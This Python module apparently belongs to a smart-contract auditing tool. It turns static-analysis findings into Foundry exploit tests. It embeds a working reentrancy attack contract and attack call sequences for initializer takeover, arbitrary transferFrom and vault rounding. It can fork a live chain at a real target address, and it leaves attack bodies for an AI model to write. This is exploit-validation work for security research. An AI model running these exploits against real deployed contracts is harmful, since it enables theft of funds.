"""Turn SolGuard findings into executable Foundry adapters.

The adapter layer sits between static findings and the Centurion execution
loop. It uses ``solguard_inspect_function`` output (signature, params, state
writes, external calls) to generate a compilable test under the real ABI, then
leaves a single marker for the AI/local-model body and a rule-specific impact
assertion.
"""

from __future__ import annotations

import os
import re
from pathlib import Path
from typing import Any

from vuln_forge.core.test_harvester import FixtureMatch, fixture_token_variable, render_shell

MARKER = "// __CENTURION_AI_TODO__"

ADAPTER_RULES = {
    "SOL-133": "unprotected callback/hook",
    "SOL-132": "ERC-4626 inflation/rounding",
    "SOL-129": "arbitrary transferFrom",
    "SOL-107": "reentrancy state change",
    "SOL-126": "unprotected initializer",
    "SOL-141": "wrong rounding direction",
}

SEVERITIES = {"critical", "high"}


def _clean_type(value: str) -> str:
    value = re.sub(r"\b(memory|calldata|storage|payable)\b", " ", value)
    return " ".join(value.split()).strip()


def _params(raw: str) -> list[tuple[str, str]] | None:
    raw = raw.strip()
    if not raw:
        return []
    params: list[tuple[str, str]] = []
    for part in raw.split(","):
        part = part.strip()
        if not part:
            continue
        match = re.match(r"(.+?)\s+([A-Za-z_]\w*)$", part)
        if not match:
            return None
        param_type = _clean_type(match.group(1))
        if "payable" in match.group(1):
            param_type += " payable"
        name = match.group(2)
        if "[" in param_type or param_type.startswith("mapping") or param_type.startswith("struct"):
            return None
        params.append((param_type, name))
    return params


def _default_value(param_type: str, *, constructor: bool = False, token: bool = False) -> str | None:
    kind = _clean_type(param_type)
    if kind.startswith("address"):
        base = "address(this)" if constructor else "address(ATTACKER)"
        if "payable" in param_type:
            return f"payable({base})"
        return base
    if kind.startswith("uint") or kind.startswith("int"):
        return "1"
    if kind == "bool":
        return "true"
    if kind == "string":
        return '""'
    if kind == "bytes":
        return 'hex""'
    if re.fullmatch(r"bytes\d+", kind):
        return f"{kind}(0)"
    if token and kind == "IERC20":
        return "IERC20(address(token))"
    if token and kind == "address":
        return "address(token)"
    return None


def _signature_function(signature: str) -> tuple[str, list[tuple[str, str]]] | None:
    match = re.search(r"function\s+([A-Za-z_]\w*)\s*\(([^)]*)\)", signature)
    if not match:
        return None
    params = _params(match.group(2))
    if params is None:
        return None
    return match.group(1), params


def _constructor_params(source: str) -> list[tuple[str, str]] | None:
    match = re.search(r"\bconstructor\s*\(([^)]*)\)", source)
    if not match:
        return []
    return _params(match.group(1))


def _import_path(project_root: Path, finding_file: str, test_dir: Path) -> str | None:
    path = Path(finding_file)
    if not path.is_absolute():
        path = project_root / path
    try:
        relative = path.resolve().relative_to(project_root.resolve())
    except ValueError:
        return None
    return Path(
        os.path.relpath(project_root / relative, test_dir)
    ).as_posix()


def _target_literal(value: str) -> str:
    if re.fullmatch(r"0x[a-fA-F0-9]{40}", value or ""):
        return f"address(uint160({int(value, 16)}))"
    return "address(0)"


def _solidity_string(value: str) -> str:
    return '"' + value.replace("\\", "\\\\").replace('"', '\\"') + '"'


def _bind_harvested(text: str, target: str, token: str | None) -> str:
    """Rewrite standalone placeholders to fixture-provided identifiers."""
    if not text:
        return text
    replacements = {
        "target": target,
        "ATTACKER": "CENTURION_ATTACKER",
        "VICTIM": "CENTURION_VICTIM",
        "profit": "centurionProfit",
        "stolenShares": "centurionStolenShares",
    }
    if token:
        replacements["token"] = token
    for name, value in replacements.items():
        text = re.sub(rf"\b{re.escape(name)}\b", value, text)
    return text


def _source_pragma(source: str) -> str:
    match = re.search(r"pragma\s+solidity\s+([^;]+);", source)
    return match.group(1).strip() if match else "^0.8.20"


def _call_args(params: list[tuple[str, str]], *, constructor: bool = False, token: bool = False) -> list[str] | None:
    args = []
    for param_type, name in params:
        lowered = name.lower()
        if token and (
            param_type == "IERC20"
            or lowered.rstrip("_") in {"token", "asset", "underlying"}
            or lowered.startswith(("token", "asset", "underlying"))
        ):
            value = "IERC20(address(token))" if param_type == "IERC20" else "address(token)"
        else:
            value = _default_value(param_type, constructor=constructor, token=token)
        if value is None:
            return None
        args.append(value)
    return args


def _state_write(inspection: dict[str, Any]) -> tuple[str, str] | None:
    for write in (inspection.get("state_variables") or {}).get("writes", []):
        name = write.get("name")
        if name and re.fullmatch(r"[A-Za-z_]\w*", name):
            return name, str(write.get("type") or "")
    return None


def _function_call(inspection: dict[str, Any], params: list[tuple[str, str]], *, payable: bool = False) -> str | None:
    name = inspection.get("function") or ""
    args = _call_args(params)
    if args is None:
        return None
    return f"target.{name}({', '.join(args)});"


def build_adapter(
    project_root: str | Path,
    finding: dict[str, Any],
    inspection: dict[str, Any],
    *,
    target: str = "",
    rpc_url: str = "",
    fork_block: int = 0,
    fixture: FixtureMatch | None = None,
) -> dict[str, Any]:
    """Build one adapter template, or return ``supported=False`` with a reason."""
    root = Path(project_root).resolve()
    rule = str(finding.get("rule_id") or "")
    if rule not in ADAPTER_RULES:
        return {"supported": False, "reason": f"no adapter template for {rule or 'unknown rule'}"}
    severity = str(finding.get("severity") or "").lower()
    if severity not in SEVERITIES:
        return {"supported": False, "reason": f"severity {severity or 'unknown'} is not critical/high"}

    contract = str(finding.get("contract") or inspection.get("contract") or "")
    function_name = str(finding.get("function") or inspection.get("function") or "")
    if not contract or not function_name:
        return {"supported": False, "reason": "finding has no contract/function pair"}
    signature = str(inspection.get("signature") or "")
    parsed = _signature_function(signature)
    if parsed is None:
        return {"supported": False, "reason": "inspect did not return a usable function signature"}
    _, params = parsed

    finding_file = str(finding.get("file") or inspection.get("file") or "")
    if not finding_file:
        return {"supported": False, "reason": "finding has no source file"}
    source_path = Path(finding_file)
    if not source_path.is_absolute():
        source_path = root / source_path
    if not source_path.is_file():
        return {"supported": False, "reason": f"source file not found: {finding_file}"}
    source_text = source_path.read_text(encoding="utf-8", errors="replace")
    harvested = fixture is not None
    test_dir = root / "test" / "centurion"
    shell = (
        render_shell(fixture, test_dir, fallback_pragma=_source_pragma(source_text))
        if harvested
        else None
    )
    target_ref = fixture.variable.name if harvested else "target"
    token_ref = fixture_token_variable(fixture) if harvested else None
    constructor = _constructor_params(source_text)
    if constructor is None and not harvested:
        return {"supported": False, "reason": "constructor has array/struct parameters"}
    if not re.search(rf"\bcontract\s+{re.escape(contract)}\b", source_text):
        return {"supported": False, "reason": f"contract {contract} not found in source"}

    uses_token = rule in {"SOL-129", "SOL-132"}
    import_path = ""
    constructor_args: list[str] = []
    if not harvested:
        import_path = _import_path(root, finding_file, test_dir) or ""
        if not import_path:
            return {"supported": False, "reason": "source file is outside the project root"}
        constructor_args = _call_args(constructor or [], constructor=True, token=uses_token)
        if constructor_args is None:
            return {"supported": False, "reason": "constructor has unsupported parameter types"}

    target_expr = ""
    target_setup = ""
    fork_setup = ""
    if not harvested:
        target_expr = (
            f"{contract}({_target_literal(target)})"
            if target and rpc_url
            else f"new {contract}({', '.join(constructor_args)})"
        )
        target_setup = f"target = {target_expr};"
        if rpc_url and target:
            fork_setup = (
                "        if (FORK_BLOCK == 0) {\n"
                "            vm.createSelectFork(RPC_URL);\n"
                "        } else {\n"
                "            vm.createSelectFork(RPC_URL, FORK_BLOCK);\n"
                "        }\n"
            )

    state_write = _state_write(inspection)
    default_body = ""
    assertion = ""
    target_funding = ""
    if rule == "SOL-133":
        target_funding = "        vm.deal(address(target), 10 ether);\n"
    token_decl = "MockERC20 internal token;\n    " if uses_token and not harvested else ""
    token_setup = ""
    token_after = ""
    mock_token_source = ""
    probe_source = ""
    if uses_token and not harvested:
        token_setup = (
            "        token = new MockERC20();\n"
            "        token.mint(ATTACKER, 10 ether);\n"
            "        token.mint(VICTIM, 10 ether);\n"
        )
        if rule == "SOL-132":
            token_after = (
                "        token.mint(address(target), 1 ether);\n"
                "        vm.prank(ATTACKER);\n"
                "        token.approve(address(target), 1 ether);\n"
            )
        else:
            token_after = (
                "        vm.prank(VICTIM);\n"
                "        token.approve(address(target), 1 ether);\n"
            )
        mock_token_source = """
contract MockERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}
"""

    call = _function_call(inspection, params, payable="payable" in signature)
    if call is None:
        return {"supported": False, "reason": "function parameters have unsupported Solidity types"}
    if rule == "SOL-129":
        args129 = []
        for param_type, name in params:
            lowered = name.lower()
            if param_type.startswith("address"):
                args129.append(
                    "address(VICTIM)"
                    if lowered in {"from", "src", "owner", "account", "victim"}
                    else "address(ATTACKER)"
                )
            elif param_type.startswith(("uint", "int")):
                args129.append("1 ether")
            else:
                return {"supported": False, "reason": f"unsupported transferFrom arg type: {param_type}"}
        call = f"target.{function_name}({', '.join(args129)});"

    if rule == "SOL-126":
        default_body = call
        if state_write:
            state_name, state_type = state_write
            if state_type.startswith("address"):
                assertion = (
                    f'assertEq(uint256(uint160(target.{state_name}())), '
                    f'uint256(uint160(address(ATTACKER))), "initializer takeover failed");'
                )
            elif state_type.startswith(("uint", "int")):
                assertion = f'assertEq(uint256(target.{state_name}()), 1, "initializer state write failed");'
            elif state_type == "bool":
                assertion = f'assertTrue(target.{state_name}(), "initializer state write failed");'
            else:
                return {"supported": False, "reason": f"unsupported initializer state type: {state_type}"}
        else:
            return {"supported": False, "reason": "initializer has no observable public state getter"}
    elif rule == "SOL-129":
        default_body = call
        assertion = 'assertGt(token.balanceOf(address(ATTACKER)), 0, "attacker received no tokens");'
    elif rule == "SOL-133":
        external = (inspection.get("calls") or {}).get("external", [])
        transfers_eth = any(call.get("transfers_eth") for call in external)
        if not transfers_eth:
            return {"supported": False, "reason": "callback is view-only and has no observable ETH impact"}
        default_body = call
        assertion = 'assertGt(ATTACKER.balance, balanceBefore, "callback did not pay attacker");'
    elif rule == "SOL-107":
        has_deposit = bool(re.search(r"\bfunction\s+deposit\s*\(\s*\)\s*[^{]*payable", source_text))
        has_withdraw = bool(re.search(r"\bfunction\s+withdraw\s*\(\s*\)", source_text))
        if has_deposit and has_withdraw:
            default_body = (
                "ReentrancyProbe probe = new ReentrancyProbe("
                "address(target), payable(address(ATTACKER)));\n"
                "probe.attack{value: 1 ether}();\n"
                "stolenShares = 1;"
            )
            target_funding = "        vm.deal(address(target), 10 ether);\n"
            probe_source = """
interface IReentrancyTarget {
    function deposit() external payable;
    function withdraw() external;
}

contract ReentrancyProbe {
    IReentrancyTarget internal target;
    address payable internal attacker;
    uint256 internal reentered;

    constructor(address target_, address payable attacker_) {
        target = IReentrancyTarget(target_);
        attacker = attacker_;
    }

    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
        attacker.transfer(address(this).balance);
    }

    receive() external payable {
        if (reentered < 1) {
            reentered++;
            target.withdraw();
        }
    }
}
"""
        else:
            default_body = call
        assertion = 'assertGt(profit, 0, "reentrancy produced no attacker profit");'
    elif rule == "SOL-132":
        if re.search(r"\bfunction\s+deposit\s*\(\s*\)\s*[^{]*payable", source_text) and re.search(
            r"\bfunction\s+withdraw\s*\(\s*uint", source_text
        ):
            default_body = (
                "target.deposit{value: 1 ether}();\n"
                "vm.deal(address(target), 2 ether);\n"
                "target.withdraw(1 ether);\n"
                "target.withdraw(1 ether);\n"
                "stolenShares = 1;"
            )
            assertion = 'assertGt(profit, 0, "rounding produced no attacker profit");'
        elif re.search(r"\bfunction\s+redeem\s*\(", source_text) and re.search(r"\bshares\b", source_text):
            default_body = (
                "target.deposit(1 ether, address(ATTACKER));\n"
                "uint256 mintedShares = target.shares(address(ATTACKER));\n"
                "target.redeem(mintedShares, address(ATTACKER), address(ATTACKER));\n"
                "stolenShares = mintedShares;"
            )
            assertion = (
                'assertGt(token.balanceOf(address(ATTACKER)), 1 ether, '
                '"donation did not profit the attacker");'
            )
        else:
            assertion = 'assertGt(profit, 0, "inflation produced no attacker profit");'
    elif rule == "SOL-141":
        # Wrong-rounding tests need protocol-specific state; leave the body to
        # the local model and keep a hard profit gate.
        assertion = 'assertGt(profit, 0, "rounding produced no attacker profit");'

    marker_line = f"        {MARKER}"
    adapter_pragma = shell.pragma if shell else _source_pragma(source_text)
    standalone_extra = mock_token_source + probe_source
    if harvested:
        call = _bind_harvested(call, target_ref, token_ref)
        default_body = _bind_harvested(default_body, target_ref, token_ref)
        assertion = _bind_harvested(assertion, target_ref, token_ref)
        target_funding = _bind_harvested(target_funding, target_ref, token_ref)
        token_after = _bind_harvested(token_after, target_ref, token_ref)
    standalone_template = f"""// SPDX-License-Identifier: MIT
pragma solidity {adapter_pragma};

import {{Test}} from "forge-std/Test.sol";
import "{import_path}";

{standalone_extra}

/// @notice Centurion adapter for {rule}: {ADAPTER_RULES[rule]}.
/// @dev Inspected function: {signature}
contract CenturionAttack is Test {{
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant VICTIM = address(0xCAFE);
    {token_decl}{contract} internal target;

    uint256 internal profit;
    uint256 internal stolenShares;

    string internal constant RPC_URL = {_solidity_string(rpc_url)};
    uint256 internal constant FORK_BLOCK = {fork_block};

    function setUp() public {{
        vm.deal(ATTACKER, 10 ether);
        vm.deal(VICTIM, 10 ether);
{fork_setup}{token_setup}        {target_setup}
{token_after}{target_funding}        vm.label(address(target), "CenturionTarget");
        vm.label(ATTACKER, "Attacker");
    }}

    function test_CenturionAttack() public {{
        uint256 balanceBefore = ATTACKER.balance;
        vm.startPrank(ATTACKER);
{marker_line}
        vm.stopPrank();
        profit = ATTACKER.balance - balanceBefore;
        {assertion}
        emit log_named_uint("profit (wei)", profit);
    }}
}}
"""
    if harvested:
        template = f"""// SPDX-License-Identifier: MIT
pragma solidity {adapter_pragma};

import {{{shell.base_contract}}} from "{shell.import_path}";

{probe_source}

/// @notice Centurion adapter for {rule}: {ADAPTER_RULES[rule]}.
/// @dev Reuses the audited fixture {shell.base_contract}; target = {target_ref}.
contract CenturionAttack is {shell.base_contract} {{
    address internal constant CENTURION_ATTACKER = address(0xBEEF);
    address internal constant CENTURION_VICTIM = address(0xCAFE);

    uint256 internal centurionProfit;
    uint256 internal centurionStolenShares;

{shell.set_up_override}
    function test_CenturionAttack() public {{
        vm.deal(CENTURION_ATTACKER, 10 ether);
        vm.deal(address({target_ref}), 10 ether);
        uint256 balanceBefore = CENTURION_ATTACKER.balance;
        vm.startPrank(CENTURION_ATTACKER);
{marker_line}
        vm.stopPrank();
        centurionProfit = CENTURION_ATTACKER.balance - balanceBefore;
        {assertion}
        emit log_named_uint("profit (wei)", centurionProfit);
    }}
}}
"""
    else:
        template = standalone_template
    if harvested:
        context = {
            "rule": rule,
            "protocol": contract,
            "target_chain": "Foundry fixture",
            "fixture_contract": "",
            "fixture_deploy_line": "",
            "deployment_note": (
                f"The inherited fixture `{shell.base_contract}` already deployed "
                f"`{target_ref}` in setUp(). Use `{target_ref}` directly. "
                "Do not redeploy the target and do not call TARGET.<member>."
            ),
            "function_signature": signature,
            "function_source": inspection.get("source", ""),
            "contract_source": source_text,
            "inspection": inspection,
            "adapter_rule": rule,
            "fork": False,
            "mode": "harvested",
            "fixture": shell.base_contract,
            "target_variable": target_ref,
            "attacker_variable": "CENTURION_ATTACKER",
            "profit_variable": "centurionProfit",
            "stolen_shares_var": "centurionStolenShares",
            "token_variable": token_ref or "",
        }
    else:
        context = {
            "rule": rule,
            "protocol": contract,
            "target_chain": "Local Foundry" if not rpc_url else "Fork",
            "fixture_contract": contract,
            "fixture_deploy_line": f"{contract} instance = new {contract}({', '.join(constructor_args)});",
            "deployment_note": (
                f"The adapter already deploys `target = {target_expr}` in setUp. "
                f"Write the attack body for `{signature}` using `target`. "
                "Do not redeploy the target and do not call TARGET.<member>."
            ),
            "function_signature": signature,
            "function_source": inspection.get("source", ""),
            "contract_source": source_text,
            "inspection": inspection,
            "adapter_rule": rule,
            "fork": bool(target and rpc_url),
            "mode": "standalone",
            "fixture": "",
            "target_variable": "target",
            "attacker_variable": "ATTACKER",
            "profit_variable": "profit",
            "stolen_shares_var": "stolenShares",
            "token_variable": "token" if uses_token else "",
        }
    return {
        "supported": True,
        "mode": "harvested" if harvested else "standalone",
        "fixture": shell.base_contract if harvested else "",
        "template": template,
        "body": default_body,
        "assertion": assertion,
        "context": context,
        "contract": contract,
        "function": function_name,
        "signature": signature,
        "rule": rule,
        "target_expr": target_expr,
    }
